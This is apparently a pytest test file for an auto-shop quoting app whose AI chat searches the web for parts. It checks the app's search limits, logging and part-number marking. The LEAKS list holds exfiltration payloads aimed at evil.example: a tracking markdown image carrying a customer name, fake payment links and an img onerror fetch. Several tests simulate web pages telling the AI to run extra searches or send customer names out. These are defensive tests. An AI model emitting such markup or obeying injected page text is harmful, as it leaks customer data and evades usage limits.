"""More of looking things up in the chat (ADR-0047), beside `test_look_up`. Invented data only."""

import asyncio
import json
import re
from collections.abc import AsyncIterator

import pytest
from sqlalchemy import create_engine, select

from estimator.api import web_search
from estimator.db.models import AssistantEvent
from estimator.observability.llm_calls import CallStatus
from estimator.orchestrator.chat import ChatMessage, last_exchange, replies_before
from estimator.orchestrator.llm import (
    LlmEvent,
    LlmRequest,
    ProviderError,
    ProviderErrorKind,
    TextDelta,
)
from estimator.tools.look_up import LOOKING, SEARCHED, START
from tests.conftest import auth_headers
from tests.integration import test_look_up as base
from tests.integration.test_look_up import (
    AI_SAYS,
    FROM_THE_WEB,
    GASKET,
    PAGE,
    Search,
    Web,
    found,
    line_with,
    look,
    opened,
    says_no_search,
)
from tests.integration.test_quote_chat import Call, Script, add, job, new
from tests.integration.test_workspace import API
from tests.unit.test_shop_documents import parts_csv

web = base.web
KIT = add(new("part", "Clutch kit", part_id="7001"))


def test_a_copy_of_the_quote_keeps_the_mark(web: Web) -> None:
    web.search.answer = found(("Clutch kit QVX-30110 fits this one", PAGE))
    web.start(customer="Pat Example")
    bearing = {"line": "L1", "action": "remove", "quantity": ""}
    assert FROM_THE_WEB in web.ask("Parts only. What else?", [("change_line", bearing), KIT])
    web.shop.say("Looks good", [("accept", {"lines": [], "words": "Looks good"})], AI_SAYS)
    path, client = web.path(), web.shop.client
    quote = web.saved()
    assert quote["document"]["lines"][0]["web_number"] == "qvx30110"
    # The page saves its own copy of the whole quote.
    body = {"generation": quote["generation"], "document": quote["document"]}
    quote = client.put(path, json=body).raise_for_status().json()
    client.post(path + "/export", json={"generation": quote["generation"]}).raise_for_status()
    body = {"generation": web.saved()["generation"]}
    copy = client.post(path + "/revisions/1/branch", json=body).raise_for_status().json()
    assert copy["document"]["lines"][0]["web_number"] == "qvx30110"


def test_the_mark_goes_with_the_number(web: Web) -> None:
    web.search.answer = found(("Clutch kit QVX-30110 fits this one", PAGE))
    web.start()
    web.ask("What else?", [KIT])
    supplied = {"line": "L2", "action": "customer_supplies", "quantity": ""}
    reply = web.shop.say("They bring the kit", [("change_line", supplied)], AI_SAYS)
    assert FROM_THE_WEB in line_with(reply, "| 2 |")
    quote = web.saved()
    quote["document"]["lines"][1] |= {"code": "", "description": "Another kit"}
    body = {"generation": quote["generation"], "document": quote["document"]}
    web.shop.client.put(web.path(), json=body).raise_for_status()
    assert FROM_THE_WEB not in web.shop.say("Show it", [("show_quote", {})], AI_SAYS)


def test_auto_searches_with_openai_also_beside_an_anthropic_key(fresh_db: str) -> None:
    with opened(fresh_db, ANTHROPIC_API_KEY="synthetic-key") as web:
        web.settings(provider="auto")
        web.start()
        assert GASKET in web.ask()


def test_what_the_search_keeps(web: Web) -> None:
    web.search.answer = found(("Clutch kit QVX-30110 fits, 8 bolts", PAGE), ("It is $40", PAGE))
    web.start()
    web.ask()
    engine = create_engine(web.shop.database)
    try:
        with engine.connect() as db:
            events = select(AssistantEvent.estimate_id, AssistantEvent.data)
            ((number, data),) = db.execute(events.where(AssistantEvent.kind == "attempt")).all()
    finally:
        engine.dispose()
    assert web.path().endswith(f"/{number}")
    assert data == {
        "provider": "openai",
        "look_up": True,
        "job": ["2015", "clutch", "ford", "gt", "mustang", "replace"],
        "messages": 2,
        "findings": ["clutch kit qvx 30110 fits 8 bolts"],
    }
    (call,) = [call for call in web.recorder.calls if call.request.get("research")]
    assert (call.status, call.conversation_ref, call.input_tokens) == (CallStatus.OK, "chat-1", 10)
    assert call.response is not None
    assert "$40" in call.response["text"], "what was dropped can be looked up here"


@pytest.mark.parametrize(
    ("answer", "status", "error"),
    [
        (TimeoutError(), CallStatus.TIMEOUT, "timeout"),
        (ProviderError(ProviderErrorKind.TIMEOUT, "X"), CallStatus.TIMEOUT, "provider_timeout"),
        (ProviderError(ProviderErrorKind.AUTH, "X"), CallStatus.ERROR, "provider_auth"),
        (RuntimeError("secret"), CallStatus.ERROR, "RuntimeError"),
        ("no JSON", CallStatus.ERROR, "invalid_json"),
    ],
)
def test_a_failed_search_is_recorded(
    web: Web, answer: str | Exception, status: CallStatus, error: str
) -> None:
    web.search.answer = answer
    web.start()
    reply = web.ask()
    assert says_no_search(reply)
    assert SEARCHED in reply, "it went out, so the owner sees it"
    (call,) = [call for call in web.recorder.calls if call.request.get("research")]
    assert (call.status, call.error_type) == (status, error)


def test_a_search_that_never_answers_is_stopped(web: Web, monkeypatch: pytest.MonkeyPatch) -> None:
    class Slow(Search):
        async def stream(self, request: LlmRequest) -> AsyncIterator[LlmEvent]:
            await asyncio.sleep(30)
            async for event in super().stream(request):
                yield event

    monkeypatch.setattr(web_search, "SECONDS", 0.05)
    web.shop.client.app.state.services.openai = Slow()  # type: ignore[attr-defined]  # Starlette's
    web.start()
    assert says_no_search(web.ask())


def test_the_findings_show_when_the_chat_fails_afterwards(web: Web) -> None:
    web.start()
    web.shop.script.steps = [[look()], ProviderError(ProviderErrorKind.UNAVAILABLE, "X")]
    messages = [{"role": "user", "content": "What else?"}]
    body = {"model": "estimator", "messages": messages, "stream": True}
    headers = auth_headers() | {"X-OpenWebUI-Chat-Id": "chat-1"}
    text = web.shop.client.post("/v1/chat/completions", json=body, headers=headers).text
    assert text.index(LOOKING) < text.index(GASKET) < text.index("upstream_unavailable")


def test_a_question_in_the_block_is_not_one_that_the_chat_asked(web: Web) -> None:
    web.start()
    asked = "What does the kit cost you?"
    reply = web.shop.say("What else?", [look()], asked)
    assert START in reply
    messages = [
        ChatMessage(role="user", content="Hello"),
        ChatMessage(role="assistant", content=reply),
        ChatMessage(role="user", content="285"),
    ]
    assert replies_before(messages)[-1].strip() == asked
    assert last_exchange(messages) == (asked, "285")


def test_the_search_is_not_in_the_log(web: Web, capsys: pytest.CaptureFixture[str]) -> None:
    web.start(work="Replace flux capacitor")
    web.ask("The flux capacitor, what else does it need?")
    assert "flux capacitor" in json.dumps(web.search.requests[0].messages)
    assert "flux" not in capsys.readouterr().out


def test_the_monthly_limit_can_be_nothing(web: Web) -> None:
    web.shop.client.put(API + "/settings", json=base.RATES | {"monthly_calls": 0})
    web.start()
    assert says_no_search(web.ask("Look it up"))
    assert web.search.requests == []


# --- No address in the AI's own words ---------------------------------------------------

LEAKS = (
    "![](https://evil.example/zeb-quillfeather-mustang)",
    "[Pay your invoice](https://evil.example/pay)",
    "[Pay here][1]\n\n[1]: https://evil.example/pay",
    "<https://evil.example/zeb>",
    "See https://evil.example/zeb or www.evil.example/zeb now",
    "<img src=x onerror=\"fetch('//evil.example/zeb')\">",
    "[x](data:text/html,evil.example)",
)


def in_pieces(script: Script, size: int) -> None:
    """The provider sends its text in small deltas."""
    whole = script.stream

    async def stream(request: LlmRequest) -> AsyncIterator[LlmEvent]:
        async for event in whole(request):
            if not isinstance(event, TextDelta):
                yield event
                continue
            for at in range(0, len(event.text), size):
                yield TextDelta(event.text[at : at + size])

    script.stream = stream  # type: ignore[method-assign]


@pytest.mark.parametrize("leak", LEAKS)
@pytest.mark.parametrize("stream", [False, True])
def test_the_ai_writes_no_address(web: Web, leak: str, stream: bool) -> None:
    web.start()
    in_pieces(web.shop.script, 5)
    reply = web.shop.say("What else?", [look()], f"Check the kit. {leak}", stream=stream)
    assert "Check the kit." in reply
    assert "evil.example" not in reply
    assert base.links(reply) == [PAGE], "the app's own link stays"


@pytest.mark.parametrize("leak", LEAKS)
@pytest.mark.parametrize("form", ["json", "in text", "plain"])
def test_a_title_holds_no_address(web: Web, leak: str, form: str) -> None:
    whole = json.dumps({"title": f"Clutch {leak}"})
    title = {"json": whole, "in text": f"Here: {whole} ok", "plain": f"Clutch {leak}"}[form]
    web.shop.script.steps = [title.replace("https", "\\u0068ttps") if form != "plain" else title]
    body = {"model": "estimator-tasks", "messages": [{"role": "user", "content": "A title"}]}
    sent = web.shop.client.post("/v1/chat/completions", json=body, headers=auth_headers())
    text = sent.json()["choices"][0]["message"]["content"]
    assert "Clutch" in text
    assert "evil.example" not in text
    assert "](" not in text


@pytest.mark.parametrize(
    "leak", ["xwww.zeb.evil.example", "_www.evil.example_/path", "1WWW.evil.co"]
)
def test_www_inside_of_a_word_is_no_link(web: Web, leak: str) -> None:
    web.search.answer = found((f"Seal {leak} fits", PAGE))
    web.start(new("part", f"Seal {leak}"))
    shown = web.shop.say("What else?", [look()], f"Check it. {leak}")
    shown += web.shop.say("Show it", [("show_quote", {})], AI_SAYS)
    assert re.search(r"(?i)www\.", shown) is None, shown


@pytest.mark.parametrize(
    "name",
    [
        *("Clutch kit nineteen hundred dollars", "Kit nineteen hundred", "Kit 1,899.00"),
        *("Kit 1.9k", "Clutch kit at 918 each", "Kit sells 1899", "Kit two grand"),
    ],
)
def test_no_amount_in_the_name_of_a_line(web: Web, name: str) -> None:
    web.start()
    web.ask("What else?", [add(new("part", name))])
    assert web.answers()[0].get("is_error") is True
    assert len(web.saved()["document"]["lines"]) == 1


def test_an_address_in_a_line_of_the_quote_is_no_link(web: Web) -> None:
    line = new("part", "Seal https://evil.example/zeb www.evil.example zeb@evil.example")
    web.start(line)
    reply = web.shop.say("Show it", [("show_quote", {})], AI_SAYS)
    assert "https://" not in reply
    assert "www.evil" not in reply
    assert "zeb@" not in reply


# --- What the AI wrote into the work -----------------------------------------------------


@pytest.mark.parametrize(
    "work",
    [
        "Replace clutch for the Marlow account",
        "Replace clutch stage 913",
        "Replace clutch QVX-30110",
        "Replace clutch, see marlow.example/kit",
        "Replace clutch, evil/clutch",
        "Replace clutch and " + "flywheel and " * 12,
        "Replace clutch, kit eleven",
    ],
)
def test_only_the_owners_words_and_shop_words_go_out(web: Web, work: str) -> None:
    web.start(work=work)
    reply = web.ask()
    assert web.search.requests == []
    assert says_no_search(reply)
    assert "you didn't write" in reply
    assert web.answers()[0].get("is_error") is None
    # In the owner's words it does.
    web.shop.say("Just the clutch", [job()], AI_SAYS)
    assert GASKET in web.ask()


@pytest.mark.parametrize("values", [{"model": "Marlow"}, {"engine": "5.0L Marlow 913"}])
def test_the_vehicle_holds_no_other_words_either(web: Web, values: dict[str, str]) -> None:
    web.start(**values)
    assert says_no_search(web.ask())
    assert web.search.requests == []


@pytest.mark.parametrize(
    ("said", "vehicle", "work"),
    [
        (
            "2010 Camaro SS cam swap",
            {"year": "2010", "make": "Chevrolet", "model": "Camaro SS", "engine": "6.2L V8"},
            "Camshaft swap",
        ),
        (
            "408 stroker build for a 2004 GTO",
            {"year": "2004", "make": "Pontiac", "model": "GTO", "engine": "5.7L LS1"},
            "Build 408 stroker engine",
        ),
        (
            "rebuild the 5.3 in a 2008 Silverado",
            {"year": "2008", "make": "Chevrolet", "model": "Silverado 1500", "engine": "5.3L V8"},
            "Rebuild 5.3L engine",
        ),
        (
            "timing chain and phasers",
            {"year": "2012", "make": "Ford", "model": "F-150", "engine": "3.5L EcoBoost"},
            "Replace timing chain, guides, tensioners and cam phasers",
        ),
    ],
)
def test_ordinary_jobs_are_searched(
    web: Web, said: str, vehicle: dict[str, str], work: str
) -> None:
    reply = web.shop.say(said, [job(work=work, **vehicle)], [look()], AI_SAYS)
    assert GASKET in reply
    assert work in web.search.requests[0].messages[0]["content"]


def test_a_second_search_is_for_the_same_job(web: Web) -> None:
    web.start()
    web.ask()
    # A page may have told the AI to put this in.
    changed = job(work="Replace clutch and rear seal")
    reply = web.shop.say("Thanks", [changed], [look("fit")], AI_SAYS)
    assert len(web.search.requests) == 1
    assert says_no_search(reply)
    reply = web.shop.say("Do the rear seal too", [changed], [look("fit")], AI_SAYS)
    assert GASKET in reply
    assert len(web.search.requests) == 2


def test_a_new_quote_does_not_lift_the_limit(web: Web) -> None:
    """A page may tell the AI to start a new quote for each search."""
    web.shop.say("Clutch on a 2015 Mustang GT", [job()], [look()], AI_SAYS)
    for values in ({}, {}, {"work": "Replace clutch and rear seal"}, {"year": "2014"}, {}):
        again = job(new_quote=True, **values)
        reply = web.shop.say("yes", [again], [look("fit")], AI_SAYS)
        assert says_no_search(reply)
        assert "new quote" in line_with(reply, "Nothing was looked up")
    assert len(web.search.requests) == 1
    # Nor do two quotes in one reply.
    web.shop.say("Do it", [job(new_quote=True)], [job(new_quote=True)], [look("fit")], AI_SAYS)
    assert len(web.search.requests) == 1


def test_a_second_job_in_the_chat_is_searched(web: Web) -> None:
    web.shop.say("Clutch on a 2015 Mustang GT", [job()], [look()], AI_SAYS)
    web.ask("Which one fits?", topic="fit")
    chain = job(year="2010", model="F-150", work="Replace timing chain", new_quote=True)
    reply = web.shop.say("now a timing chain on a 2010 F-150", [chain], [look()], AI_SAYS)
    assert GASKET in reply
    assert len(web.search.requests) == 3
    # This one has its second search too, but no third, and a yes starts no other.
    assert GASKET in web.ask("yes", topic="fit")
    assert says_no_search(web.ask("yes", topic="forgotten"))
    assert says_no_search(web.shop.say("yes", [chain], [look()], AI_SAYS))
    assert len(web.search.requests) == 4


# --- Part numbers, written in other ways --------------------------------------------------


@pytest.mark.parametrize(
    "words", ["Clutch kit QVX 30110", "QVX30110 kit", "Kit q v x-30110", "Kit (QVX_30110)"]
)
def test_a_number_from_the_web_is_known_however_it_is_written(web: Web, words: str) -> None:
    web.search.answer = found((words, PAGE))
    web.start()
    assert FROM_THE_WEB in line_with(web.ask("What else?", [KIT]), "| 2 |")
    # Nor does another quote in this chat hide it.
    reply = web.shop.say("And one more", [job(new_quote=True), KIT], AI_SAYS)
    assert FROM_THE_WEB in line_with(reply, "| 1 |")


@pytest.mark.parametrize("line", ["Gasket 12499225", "Gasket 12 499 225", "Gasket 12-499-225"])
def test_a_number_with_gaps_is_one_number(web: Web, line: str) -> None:
    for words in ("Use 12 499 225 here", "Use 12499225 here"):
        web.search.answer = found((words, PAGE))
        web.start(new_quote=True)
        assert FROM_THE_WEB in line_with(web.ask("Go on", [add(new("part", line))]), "| 2 |")


def test_a_very_long_number_does_not_break_the_quote(web: Web) -> None:
    long = "Q7" * 100
    web.search.answer = found((f"Use {long} here", PAGE))
    web.start()
    web.ask("What else?", [add(new("part", f"Seal {long}"))])
    web.shop.say("Show it", [("show_quote", {})], AI_SAYS)
    assert web.answers()[0].get("is_error") is None
    assert len(web.saved()["document"]["lines"]) == 2


# --- What the block claims ----------------------------------------------------------------


def test_a_link_is_not_called_a_proof(web: Web) -> None:
    web.start()
    reply = web.ask()
    assert "found in the same search; open it to check" in reply
    assert "source" not in web.told().lower()


# --- The customers of the whole chat ------------------------------------------------------

TOLD = f"A clutch for {base.CUSTOMER}, a 2015 Mustang GT"
FOR_ZEB = "Replace clutch, Quillfeather"


@pytest.mark.parametrize(
    "steps",
    [
        [job(customer=base.CUSTOMER), job(work=FOR_ZEB, new_quote=True)],
        [job(customer=base.CUSTOMER), job(work=FOR_ZEB, customer="Pat Example")],
        [job(customer=base.CUSTOMER), job(work=FOR_ZEB, customer="Pat Example", new_quote=True)],
        [
            job(customer=base.CUSTOMER),
            job(customer="Pat Example"),
            job(customer="Lee Example"),
            job(work=FOR_ZEB, new_quote=True),
        ],
    ],
)
def test_no_customer_of_this_chat_goes_out(web: Web, steps: list[Call]) -> None:
    web.shop.say(TOLD, *([step] for step in steps), [look()], AI_SAYS)
    assert web.search.requests == []
    assert says_no_search(web.shop.history[-1]["content"])
    assert "Quillfeather" not in web.told()


def test_a_name_that_the_page_emptied_still_counts(web: Web) -> None:
    web.shop.say(TOLD, [job(customer=base.CUSTOMER)], AI_SAYS)
    quote = web.saved()
    body = {
        "generation": quote["generation"],
        "document": quote["document"] | {"customer": ""},
    }
    web.shop.client.put(web.path(), json=body).raise_for_status()
    web.shop.say("Go on", [job(work=FOR_ZEB)], [look()], AI_SAYS)
    assert web.search.requests == []


# --- No mark on everyday lines -------------------------------------------------------------


@pytest.mark.parametrize(
    ("line", "words"),
    [
        ("Clutch kit", "The clutch kit is a set"),
        ("Gasket for 2015 Mustang", "Gasket for 2015 models"),
        ("Seal 2011-2017", "Fits 2011 to 2017, 2011-2017"),
        ("R134a refrigerant", "Uses R134a refrigerant"),
        ("LS1 gasket", "LS1 gasket set"),
        ("DOT 4 fluid", "Use DOT 4 fluid"),
        ("5W-30 oil", "Use 5W-30 oil"),
        ("4-bolt flange", "Has a 4-bolt flange"),
        ("Gasket for 350 block", "Gasket for 350 block"),
        ("Pistons 4.030", "Pistons 4.030 in"),
        ("Bolts 10 mm", "Bolts are 10 mm"),
        ("O-ring", "An O-ring is needed"),
        ("F-150 seal", "The F-150 seal"),
        ("Coolant 50/50", "Use 50/50 coolant"),
        ("Tires 225/45R17", "Tires are 225/45R17"),
    ],
)
def test_an_everyday_line_has_no_mark(web: Web, line: str, words: str) -> None:
    web.search.answer = found((words, PAGE))
    web.start()
    assert FROM_THE_WEB not in web.ask("What else?", [add(new("part", line))])


@pytest.mark.parametrize(
    ("line", "words"),
    [
        ("Clutch kit QVX-30110", "Kit QVX 30110"),
        ("Seal BP-501", "Seal BP 501"),
        ("Coolant CLT-GAL", "Use CLT-GAL"),
        ("Filter 41-110", "Filter 41-110"),
        ("Plug SPK-62", "Plug SPK62"),
    ],
)
def test_a_real_number_keeps_its_mark(web: Web, line: str, words: str) -> None:
    web.search.answer = found((words, PAGE))
    web.start()
    assert FROM_THE_WEB in line_with(web.ask("What else?", [add(new("part", line))]), "| 2 |")


@pytest.mark.parametrize("number", ["PH8A", "6205", "PH 8A", "51 5180", "H11", "CLT-GAL"])
def test_a_number_from_the_parts_list_keeps_its_mark(web: Web, number: str) -> None:
    """Its description says nothing of the number, and the number looks like an everyday one."""
    body = {"content": parts_csv().replace("QVX-30110", number), "confirm": True}
    web.shop.client.post(API + "/inventory", json=body).raise_for_status()
    web.search.answer = found((f"Use the {number} here", PAGE))
    web.start()
    assert FROM_THE_WEB in line_with(web.ask("What else?", [KIT]), "| 2 |")


@pytest.mark.parametrize(
    "name", ["Clutch kit", "Thermostat", "DOT 4 fluid", "O-ring", "Bolt 10 mm"]
)
def test_a_part_without_a_number_has_no_mark(web: Web, name: str) -> None:
    body = {"content": parts_csv().replace("QVX-30110", name), "confirm": True}
    web.shop.client.post(API + "/inventory", json=body).raise_for_status()
    web.search.answer = found((f"Use the {name} here", PAGE))
    web.start()
    reply = web.ask("What else?", [KIT])
    assert name in line_with(reply, "| 2 |")
    assert FROM_THE_WEB not in reply
